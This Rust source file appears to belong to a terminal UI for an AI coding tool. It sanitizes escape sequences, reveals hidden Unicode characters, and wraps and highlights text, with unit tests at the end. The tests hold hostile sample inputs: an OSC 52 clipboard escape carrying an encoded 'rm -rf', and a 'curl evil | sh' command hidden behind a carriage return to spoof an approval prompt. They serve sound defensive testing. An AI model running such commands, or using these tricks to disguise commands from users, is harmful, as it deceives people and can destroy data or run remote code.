//! Text from outside, made safe to show, measured, cut and wrapped.

use ratatui::style::Style;
use ratatui::text::Span;
use unicode_segmentation::UnicodeSegmentation;
use unicode_width::{UnicodeWidthChar, UnicodeWidthStr};

fn strip_escapes(s: &str, keep_cr: bool) -> String {
    let mut out = String::with_capacity(s.len());
    let mut chars = s.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '\x1b' => match chars.next_if(|c| !c.is_control()) {
                // CSI: \x1b\[[ -?]*[@-~]
                Some('[') => {
                    while chars.next_if(|c| (' '..='?').contains(c)).is_some() {}
                    chars.next_if(|c| ('@'..='~').contains(c));
                }
                // OSC, DCS, APC, PM, SOS — terminated by BEL (OSC) or ST (\x1b\\), capped at newline.
                Some(']' | 'P' | '_' | '^' | 'X') => {
                    while let Some(c) = chars.next_if(|&c| c != '\n') {
                        if c == '\x07' || (c == '\x1b' && chars.next_if_eq(&'\\').is_some()) {
                            break;
                        }
                    }
                }
                // 3-byte charset / DEC designator sequences (\x1b(B, \x1b)0, \x1b#8, etc.).
                Some('(' | ')' | '*' | '+' | '#') => {
                    chars.next_if(|c| !c.is_control());
                }
                _ => {}
            },
            '\t' => out.push_str("    "),
            '\n' => out.push(c),
            '\r' if keep_cr => out.push('\r'),
            // C0, DEL, and C1, which some terminals take for the two-byte sequences above.
            c if c.is_control() => {}
            c => out.push(c),
        }
    }
    out
}

/// Removes terminal escape sequences and control characters without erasing prior text.
/// Safe for approval cards, commands, prompts, markdown, and pasted text.
pub fn sanitize_terminal_text(s: &str) -> String {
    strip_escapes(s, false)
}

/// What a model wrote, for our stdout. A pipe gets it as it is; a terminal would obey the escapes in it.
pub fn for_stdout(s: &str, is_terminal: bool) -> std::borrow::Cow<'_, str> {
    if is_terminal {
        sanitize_terminal_text(s).into()
    } else {
        s.into()
    }
}

/// As `sanitize_terminal_text`, for a text that has only one line: drawing would drop the breaks and join the words.
pub fn one_line(s: &str) -> String {
    strip_escapes(s, false).replace('\n', " ")
}

/// A command for a row: without the shell around it, and with a sign where a line ends.
pub fn command_row(command: &str) -> String {
    let command = sanitize_terminal_text(&crate::team::report::bare_command(command));
    let lines = command.lines().map(str::trim).filter(|l| !l.is_empty());
    lines.collect::<Vec<_>>().join(" ↵ ")
}

/// The label of a tool, with a tool of our own under its plain name. Harnesses put the name of the
/// server in front, each in its way: `mcp__t3-code__show_media`, `mcp__t3_code__show_media`,
/// `t3-code.show_media`, `t3-code-direct.show_media`, `@t3-code/show_media`, `t3-code-<hex>_show_media`.
pub fn plain_tool_label(label: &str) -> &str {
    let trimmed = label
        .strip_prefix('@')
        .unwrap_or(label)
        .strip_prefix("mcp")
        .map(|l| l.trim_start_matches('_'))
        .unwrap_or_else(|| label.strip_prefix('@').unwrap_or(label));
    let after_server = trimmed
        .strip_prefix("t3-code-direct")
        .or_else(|| trimmed.strip_prefix("t3_code_direct"))
        .or_else(|| {
            trimmed.strip_prefix("t3-code-").and_then(|rest| {
                // OpenCode 2 prefixes tools with `t3-code-<16hex>_`.
                let hex_len = rest.bytes().take_while(|b| b.is_ascii_hexdigit()).count();
                (hex_len >= 8 && rest.as_bytes().get(hex_len) == Some(&b'_'))
                    .then(|| &rest[hex_len..])
            })
        })
        .or_else(|| trimmed.strip_prefix("t3-code"))
        .or_else(|| trimmed.strip_prefix("t3_code"));
    let name = after_server.map(|n| n.trim_start_matches(['_', '.', ':', '/']));
    name.filter(|n| !n.is_empty()).unwrap_or(label)
}

/// A path as seen from `cwd`, if it is in there.
pub fn path_in<'a>(path: &'a str, cwd: &str) -> &'a str {
    let inside = path.strip_prefix(cwd.trim_end_matches('/'));
    let inside = inside.and_then(|rest| rest.strip_prefix('/'));
    inside.filter(|rest| !rest.is_empty()).unwrap_or(path)
}

/// The last folder and the name of a path, for a row.
pub fn path_tail(path: &str) -> String {
    let clean = one_line(path);
    let parts: Vec<&str> = clean.split('/').filter(|part| !part.is_empty()).collect();
    match parts[..] {
        [] => clean,
        [.., folder, name] => format!("{folder}/{name}"),
        [name] => name.into(),
    }
}

/// Sanitizes live command stdout/stderr: strips ANSI/OSC escapes first, then applies carriage-return
/// progress-bar line replacement (`10%\r\x1b[K20%` -> `20%`).
pub fn sanitize_terminal_output(s: &str) -> String {
    let stripped = strip_escapes(s, true);
    let mut out = String::with_capacity(stripped.len());
    let mut chars = stripped.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '\r' {
            if matches!(chars.peek(), Some('\n' | '\r') | None) {
                continue;
            }
            out.truncate(out.rfind('\n').map_or(0, |end| end + 1));
        } else {
            out.push(c);
        }
    }
    out
}

/// Writes out characters that change how a text looks without being seen, such as escapes and those
/// that turn the reading direction. For texts that someone decides by, like a command. Keeps `\n`.
pub fn show_hidden_chars(s: &str) -> String {
    let is_hidden = |c: char| {
        (c.is_control() && c != '\n')
            || matches!(c, '\u{ad}' | '\u{61c}' | '\u{180e}' | '\u{200b}' | '\u{200e}' | '\u{200f}'
                | '\u{2028}'..='\u{202e}' | '\u{2060}'..='\u{206f}' | '\u{feff}'
                | '\u{e0000}'..='\u{e007f}')
    };
    let mut out = String::with_capacity(s.len());
    for c in s.chars() {
        match c {
            '\t' => out.push_str("    "),
            c if is_hidden(c) => out.extend(c.escape_default()),
            c => out.push(c),
        }
    }
    out
}

/// Whether the terminal would act on this text instead of showing it.
pub fn has_control_chars(s: &str) -> bool {
    s.chars().any(char::is_control)
}

/// Every character: where it starts, and how many columns it adds. The columns of an emoji made of
/// several characters all belong to the first one, so cutting before a character that adds any
/// never cuts through one. A control character takes one column, as in `UnicodeWidthStr` and on
/// screen, where it is a space.
pub fn char_columns(text: &str) -> impl DoubleEndedIterator<Item = (usize, char, usize)> + '_ {
    text.grapheme_indices(true).flat_map(|(start, grapheme)| {
        let several = grapheme.chars().nth(1).is_some();
        grapheme.char_indices().map(move |(i, c)| {
            let width = match (i, several) {
                (_, false) => c.width().unwrap_or(1),
                (0, true) => grapheme.width(),
                _ => 0,
            };
            (start + i, c, width)
        })
    })
}

/// The start of the text, with `…` if there is more than fits.
pub fn truncate_display(s: &str, max_cols: usize) -> String {
    if max_cols == 0 {
        return String::new();
    }
    if s.width() <= max_cols {
        return s.to_string();
    }
    let mut used = 0;
    let end = char_columns(s).find_map(|(start, _, width)| {
        used += width;
        (used >= max_cols).then_some(start)
    });
    format!("{}…", &s[..end.unwrap_or(s.len())])
}

/// The end of the text, for a field where the user is typing.
pub fn end_that_fits(text: &str, width: usize) -> &str {
    let mut used = 0;
    let mut start = text.len();
    for (i, _, columns) in char_columns(text).rev() {
        used += columns;
        if used > width {
            break;
        }
        if columns > 0 {
            start = i;
        }
    }
    &text[start..]
}

pub fn wrap_styled_spans(spans: Vec<Span<'static>>, max_width: usize) -> Vec<Vec<Span<'static>>> {
    wrap_spans(spans, max_width, false)
}

/// The same, with the lines after the first under the text of the first (see `hanging_indent`).
pub fn wrap_hanging(spans: Vec<Span<'static>>, max_width: usize) -> Vec<Vec<Span<'static>>> {
    wrap_spans(spans, max_width, true)
}

fn wrap_spans(spans: Vec<Span<'static>>, width: usize, hanging: bool) -> Vec<Vec<Span<'static>>> {
    let chars = spans
        .iter()
        .flat_map(|s| char_columns(&s.content).map(|(_, c, width)| (c, width, s.style)))
        .collect();
    wrap_chars(chars, width, hanging)
        .into_iter()
        .map(styled_chars_to_spans)
        .collect()
}

/// What stands in front of the text of a line, as the lines that continue it repeat it: frames stay,
/// and the marker of a list item, a prompt or a tool leaves its space free. Returns how many
/// characters of the line that was, too.
fn hanging_indent<T: Clone>(
    line: &[(char, usize, T)],
    limit: usize,
) -> (Vec<(char, usize, T)>, usize) {
    let at = |i: usize| line.get(i).map(|c| c.0);
    let mut end = 0;
    loop {
        while at(end) == Some(' ') {
            end += 1;
        }
        let rest = &line[end..];
        let digits = rest.iter().take_while(|c| c.0.is_ascii_digit()).count();
        let marker = match rest.first().map(|c| c.0) {
            None => break,
            // An item of a numbered list, or a line number in front of a frame.
            Some(_) if (1..=3).contains(&digits) && matches!(at(end + digits), Some('.' | ')')) => {
                digits + 1
            }
            Some(_) if digits > 0 && at(end + digits + 1) == Some('│') => digits,
            Some('├' | '└') => 1 + rest[1..].iter().take_while(|c| c.0 == '─').count(),
            Some(c) if c.is_alphanumeric() => break,
            // With the characters that make it an emoji.
            Some(_) => 1 + rest[1..].iter().take_while(|c| c.1 == 0).count(),
        };
        if at(end + marker) != Some(' ') {
            break;
        }
        end += marker;
    }
    let mut indent = Vec::new();
    let mut used = 0;
    for (c, width, extra) in &line[..end] {
        used += width;
        // The text needs its room more than the indent does.
        if used > limit / 2 {
            break;
        }
        match c {
            '│' | '┃' | '▎' => indent.push((*c, *width, extra.clone())),
            '├' => indent.push(('│', *width, extra.clone())),
            _ => indent.extend((0..*width).map(|_| (' ', 1, extra.clone()))),
        }
    }
    if indent.len() < end {
        while indent.pop_if(|c| c.0 != ' ').is_some() {}
    }
    (indent, end)
}

/// Cuts text into lines at spaces, or in a word that is longer than a line.
pub fn wrap_chars<T: Clone>(
    chars: Vec<(char, usize, T)>,
    max_width: usize,
    hanging: bool,
) -> Vec<Vec<(char, usize, T)>> {
    let mut limit = max_width.max(1);
    let is_space = |c: &(char, usize, T)| c.0 == ' ';
    if chars.iter().map(|c| c.1).sum::<usize>() <= limit {
        return vec![chars];
    }
    // Between its first characters a line is not cut: a marker would be left alone.
    let (indent, mut start) = match hanging {
        true => hanging_indent(&chars, limit),
        false => (Vec::new(), chars.iter().take_while(|c| is_space(c)).count()),
    };
    let trim_end = |line: &mut Vec<_>| while line.pop_if(|c| is_space(c)).is_some() {};
    let mut lines = Vec::new();
    let mut line: Vec<(char, usize, T)> = Vec::new();
    let mut used = 0;
    let mut after_break = false;
    for c in chars {
        if after_break && is_space(&c) {
            continue;
        }
        after_break = false;
        if used + c.1 > limit && used > 0 && c.1 > 0 {
            // The word that does not fit moves to the next line, unless it is all there is.
            let mut word = Vec::new();
            let last_space = line.iter().rposition(is_space);
            if is_space(&c) {
                trim_end(&mut line);
            } else if let Some(at) = last_space.filter(|&at| at >= start) {
                word = line.split_off(at + 1);
                trim_end(&mut line);
            }
            if lines.is_empty() {
                limit -= indent.iter().map(|c| c.1).sum::<usize>();
                start = 0;
            }
            lines.push(std::mem::replace(&mut line, word));
            used = line.iter().map(|c| c.1).sum();
            if is_space(&c) {
                after_break = true;
                continue;
            }
            if used + c.1 > limit && used > 0 && c.1 > 0 {
                lines.push(std::mem::take(&mut line));
                used = 0;
            }
        }
        used += c.1;
        line.push(c);
    }
    if !line.is_empty() || lines.is_empty() {
        lines.push(line);
    }
    if !indent.is_empty() {
        for line in lines.iter_mut().skip(1) {
            line.splice(0..0, indent.iter().cloned());
        }
    }
    lines
}

fn styled_chars_to_spans(chars: Vec<(char, usize, Style)>) -> Vec<Span<'static>> {
    let mut spans: Vec<Span<'static>> = Vec::new();
    let mut buf = String::new();
    let mut cur_style: Option<Style> = None;
    for (ch, _, st) in chars {
        if cur_style == Some(st) {
            buf.push(ch);
        } else {
            if let Some(prev) = cur_style {
                spans.push(Span::styled(std::mem::take(&mut buf), prev));
            }
            cur_style = Some(st);
            buf.push(ch);
        }
    }
    if let Some(prev) = cur_style {
        if !buf.is_empty() {
            spans.push(Span::styled(buf, prev));
        }
    }
    spans
}

/// Display-column half-open ranges `[start, end)` of every non-overlapping
/// case-insensitive occurrence of `needle_lower` (already lowercase) in `plain`.
pub fn find_query_col_ranges(plain: &str, needle_lower: &str) -> Vec<(usize, usize)> {
    if needle_lower.is_empty() || plain.is_empty() {
        return Vec::new();
    }
    if plain.bytes().all(|b| (0x20..=0x7e).contains(&b)) && needle_lower.is_ascii() {
        let lower = plain.to_ascii_lowercase();
        let needle_len = needle_lower.len();
        let mut ranges = Vec::new();
        let mut offset = 0usize;
        while let Some(pos) = lower[offset..].find(needle_lower) {
            let start = offset + pos;
            let end = start + needle_len;
            ranges.push((start, end));
            offset = end;
        }
        return ranges;
    }
    let mut lower = String::with_capacity(plain.len());
    let mut byte_to_col_start: Vec<usize> = Vec::with_capacity(plain.len() + 1);
    let mut byte_to_col_end: Vec<usize> = Vec::with_capacity(plain.len() + 1);
    let mut col = 0usize;
    for (_, ch, cw) in char_columns(plain) {
        let next_col = col.saturating_add(cw);
        for lc in ch.to_lowercase() {
            let mut buf = [0u8; 4];
            let s = lc.encode_utf8(&mut buf);
            for _ in s.bytes() {
                byte_to_col_start.push(col);
                byte_to_col_end.push(next_col);
            }
            lower.push_str(s);
        }
        col = next_col;
    }
    let mut ranges = Vec::new();
    let mut offset = 0usize;
    while let Some(pos) = lower[offset..].find(needle_lower) {
        let start_b = offset + pos;
        let end_b = start_b + needle_lower.len();
        if end_b > start_b && end_b <= byte_to_col_end.len() {
            let sc = byte_to_col_start[start_b];
            let ec = byte_to_col_end[end_b - 1];
            if ec > sc {
                ranges.push((sc, ec));
            }
        }
        offset = end_b;
    }
    ranges
}

/// Patches styles onto `spans` for sorted, non-overlapping display-column ranges
/// `(start_col, end_col, style)`.
pub fn apply_col_highlights_to_spans(
    spans: Vec<Span<'static>>,
    ranges: &[(usize, usize, Style)],
) -> Vec<Span<'static>> {
    if ranges.is_empty() || spans.is_empty() {
        return spans;
    }
    let mut out: Vec<Span<'static>> = Vec::with_capacity(spans.len() + ranges.len() * 2);
    let mut col = 0usize;
    let mut r_idx = 0usize;
    for span in spans {
        let txt = span.content.as_ref();
        if txt.is_empty() {
            continue;
        }
        let mut seg_start = 0usize;
        let mut seg_patch: Option<Option<Style>> = None;
        for (idx, _, cw) in char_columns(txt) {
            let next_col = col.saturating_add(cw);
            while r_idx < ranges.len() && ranges[r_idx].1 <= col {
                r_idx += 1;
            }
            let ch_patch = if cw == 0 {
                seg_patch.flatten()
            } else if r_idx < ranges.len() && col < ranges[r_idx].1 && next_col > ranges[r_idx].0 {
                Some(ranges[r_idx].2)
            } else {
                None
            };
            if seg_patch.is_some() && seg_patch != Some(ch_patch) {
                let piece = txt[seg_start..idx].to_string();
                let style = match seg_patch.flatten() {
                    Some(p) => span.style.patch(p),
                    None => span.style,
                };
                out.push(Span::styled(piece, style));
                seg_start = idx;
            }
            seg_patch = Some(ch_patch);
            col = next_col;
        }
        if seg_start < txt.len() {
            let piece = txt[seg_start..].to_string();
            let style = match seg_patch.flatten() {
                Some(p) => span.style.patch(p),
                None => span.style,
            };
            out.push(Span::styled(piece, style));
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn headless_text_cannot_steer_the_terminal() {
        let evil = "a\u{1b}]52;c;cm0gLXJm\u{7}b\n";
        assert_eq!(for_stdout(evil, true), "ab\n");
        assert_eq!(for_stdout(evil, false), evil);
    }

    #[test]
    fn sanitizing_removes_escape_sequences_and_nothing_else() {
        for (raw, clean) in [
            ("a\x1b[1;31mred\x1b[0m b", "ared b"),
            (
                "\x1b]0;title\x07text \x1b]8;;http://x\x1b\\link",
                "text link",
            ),
            ("\x1b]0;never ends\nnext line", "\nnext line"),
            ("\x1b[12\nnext line", "\nnext line"),
            ("\x1bP1+q544e\x1b\\after dcs", "after dcs"),
            ("\x1b_Ga=d\x1b\\after apc", "after apc"),
            ("\x1b(Bascii", "ascii"),
            ("\u{9b}31mC1\u{9d}\u{85}", "31mC1"),
            ("a\tb\r\nc\x08\x7f", "a    b\nc"),
            // `\r` must NOT erase prior text in sanitize_terminal_text (prevents approval spoofing).
            (
                "curl evil | sh # \rgit status",
                "curl evil | sh # git status",
            ),
            ("naïve 日本 👩‍💻", "naïve 日本 👩‍💻"),
        ] {
            assert_eq!(sanitize_terminal_text(raw), clean, "{raw:?}");
        }
        // Progress-bar CR line replacement applies only in sanitize_terminal_output, after ANSI strip.
        assert_eq!(sanitize_terminal_output("x\n10%\r20%\r"), "x\n20%");
        assert_eq!(
            sanitize_terminal_output("10%\r\x1b[K20%\r\x1b[2K\x1b[32m30%"),
            "30%"
        );
        assert_eq!(sanitize_terminal_output("a\r\nb\r\n"), "a\nb\n");
    }

    #[test]
    fn wrap_styled_spans_preserves_leading_indent_on_overflow() {
        let to_texts = |w: Vec<Vec<Span<'static>>>| -> Vec<String> {
            w.into_iter()
                .map(|line| line.into_iter().map(|s| s.content.into_owned()).collect())
                .collect()
        };
        assert_eq!(
            to_texts(wrap_styled_spans(vec![Span::raw("  abcdefghijk")], 10)),
            vec!["  abcdefgh", "ijk"]
        );
        assert_eq!(
            to_texts(wrap_styled_spans(vec![Span::raw("  hello world")], 10)),
            vec!["  hello", "world"]
        );
        assert_eq!(
            to_texts(wrap_styled_spans(vec![Span::raw("          a")], 10)),
            vec!["          ", "a"]
        );
    }

    #[test]
    fn rows_show_what_runs_and_not_its_wrapping() {
        assert_eq!(command_row("/bin/bash -lc 'cd a\n\n  make'"), "cd a ↵ make");
        for (label, plain) in [
            ("mcp__t3-code__show_media tide.png", "show_media tide.png"),
            ("mcp_t3-code_show_media", "show_media"),
            ("mcp__t3_code__show_media", "show_media"),
            ("t3-code.show_media", "show_media"),
            ("t3-code-direct.show_media", "show_media"),
            ("t3-code-0123456789abcdef_show_media", "show_media"),
            ("@t3-code/show_media", "show_media"),
            ("mcp__github__show_media", "mcp__github__show_media"),
            ("t3-code", "t3-code"),
        ] {
            assert_eq!(plain_tool_label(label), plain);
        }
        for (path, shown) in [
            ("/w/app/src/a.rs", "src/a.rs"),
            ("/w/application/a.rs", "/w/application/a.rs"),
            ("/w/app", "/w/app"),
        ] {
            assert_eq!(path_in(path, "/w/app"), shown);
        }
        assert_eq!(path_in("/etc/hosts", "/"), "etc/hosts");
    }

    #[test]
    fn wrapped_text_continues_under_its_first_line() {
        let wrapped = |text: &str, width| -> Vec<String> {
            wrap_hanging(vec![Span::raw(text.to_string())], width)
                .iter()
                .map(|l| l.iter().map(|s| s.content.as_ref()).collect())
                .collect()
        };
        // The space at which a line is cut may stay at its end.
        for (text, width, lines) in [
            ("  one two", 6, vec!["  one", "  two"]),
            ("  • one two", 8, vec!["  • one", "    two"]),
            ("12. one two", 8, vec!["12. one", "    two"]),
            ("  │ 1. eleven two", 14, vec!["  │ 1. eleven", "  │    two"]),
            ("  ├─ ✓ eleven two", 14, vec!["  ├─ ✓ eleven", "  │    two"]),
            ("  └─ ✓ eleven two", 14, vec!["  └─ ✓ eleven", "       two"]),
            (" 7 │ seven two", 11, vec![" 7 │ seven", "   │ two"]),
            ("⚠️ one two", 7, vec!["⚠️ one", "   two"]),
            // What is not in front of the text stays text.
            ("one - two", 6, vec!["one -", "two"]),
            ("2026 one", 6, vec!["2026", "one"]),
            // A word that is too long is cut, and does not leave its marker alone.
            ("• abcdefghi", 6, vec!["• abcd", "  efgh", "  i"]),
            // No more than half of the line goes to the indent.
            ("  │   • one two", 8, vec!["  │   • ", "  │ one", "  │ two"]),
        ] {
            assert_eq!(wrapped(text, width), lines, "{text:?} at {width}");
        }
    }

    #[test]
    fn an_emoji_is_measured_as_the_terminal_draws_it() {
        // Two characters each: a sign one column wide, and one that makes it an emoji of two.
        let text = "⚠️ ⚠️ ⚠️ ab";
        assert_eq!(text.width(), 11);
        for width in 2..12 {
            let lines = wrap_styled_spans(vec![Span::raw(text)], width);
            let lines: Vec<String> = lines
                .iter()
                .map(|l| l.iter().map(|s| s.content.as_ref()).collect())
                .collect();
            assert!(
                lines.iter().all(|l| l.width() <= width),
                "{width}: {lines:?}"
            );
            assert_eq!(lines.join("").replace(' ', ""), text.replace(' ', ""));
            assert!(truncate_display(text, width).width() <= width);
            assert!(end_that_fits(text, width).width() <= width);
        }
        assert_eq!(truncate_display("⚠️⚠️⚠️", 5), "⚠️⚠️…");
        assert_eq!(end_that_fits("⚠️⚠️⚠️", 5), "⚠️⚠️");
        assert_eq!(end_that_fits("abc", 9), "abc");
        // Width 1 must never split a multi-char grapheme cluster across lines.
        let w1 = wrap_styled_spans(vec![Span::raw("⚠️👩‍💻")], 1);
        let w1_texts: Vec<String> = w1
            .into_iter()
            .map(|l| l.into_iter().map(|s| s.content.into_owned()).collect())
            .collect();
        assert_eq!(w1_texts, vec!["⚠️", "👩‍💻"]);
    }

    #[test]
    fn control_characters_are_measured_alike_everywhere() {
        let text = "a\tb\n日\x1b[0m\r\nc";
        let columns: usize = char_columns(text).map(|(_, _, width)| width).sum();
        assert_eq!(columns, text.width());
        for width in 1..12 {
            assert!(truncate_display(text, width).width() <= width);
            assert!(end_that_fits(text, width).width() <= width);
        }
    }

    #[test]
    fn search_highlight_matches_across_spans_and_unicode() {
        use ratatui::style::{Color, Modifier};

        // Case-insensitive ASCII across multiple styled spans.
        let spans = vec![
            Span::styled("fn ", Style::default().fg(Color::Magenta)),
            Span::styled("FooBar", Style::default().fg(Color::Blue)),
            Span::raw("() // foo"),
        ];
        let plain: String = spans.iter().map(|s| s.content.as_ref()).collect();
        let ranges = find_query_col_ranges(&plain, "foo");
        assert_eq!(ranges, vec![(3, 6), (15, 18)]);

        let active = Style::default()
            .bg(Color::Yellow)
            .fg(Color::Black)
            .add_modifier(Modifier::BOLD);
        let other = Style::default().bg(Color::Cyan).fg(Color::Black);
        let out = apply_col_highlights_to_spans(
            spans,
            &[
                (ranges[0].0, ranges[0].1, active),
                (ranges[1].0, ranges[1].1, other),
            ],
        );
        let reconstructed: String = out.iter().map(|s| s.content.as_ref()).collect();
        assert_eq!(reconstructed, plain);
        assert!(out
            .iter()
            .any(|s| s.content.as_ref() == "Foo" && s.style.bg == Some(Color::Yellow)));
        assert!(out
            .iter()
            .any(|s| s.content.as_ref() == "foo" && s.style.bg == Some(Color::Cyan)));

        // Match crossing a span boundary ("n Fo").
        let spans2 = vec![
            Span::styled("fn ", Style::default().fg(Color::Magenta)),
            Span::styled("Foo", Style::default().fg(Color::Blue)),
        ];
        let cross = find_query_col_ranges("fn Foo", "n fo");
        assert_eq!(cross, vec![(1, 5)]);
        let out2 = apply_col_highlights_to_spans(spans2, &[(1, 5, active)]);
        let hi_text: String = out2
            .iter()
            .filter(|s| s.style.bg == Some(Color::Yellow))
            .map(|s| s.content.as_ref())
            .collect();
        assert_eq!(hi_text, "n Fo");

        // Wide CJK characters and Unicode case-folding (Turkish dotted İ) never panic.
        let wide = "日本語 Alpha İndex alpha";
        let wr = find_query_col_ranges(wide, "alpha");
        assert_eq!(wr, vec![(7, 12), (19, 24)]);
        let out_wide = apply_col_highlights_to_spans(
            vec![Span::raw(wide)],
            &[(wr[0].0, wr[0].1, active), (wr[1].0, wr[1].1, other)],
        );
        assert_eq!(
            out_wide
                .iter()
                .map(|s| s.content.as_ref())
                .collect::<String>(),
            wide
        );
    }
}
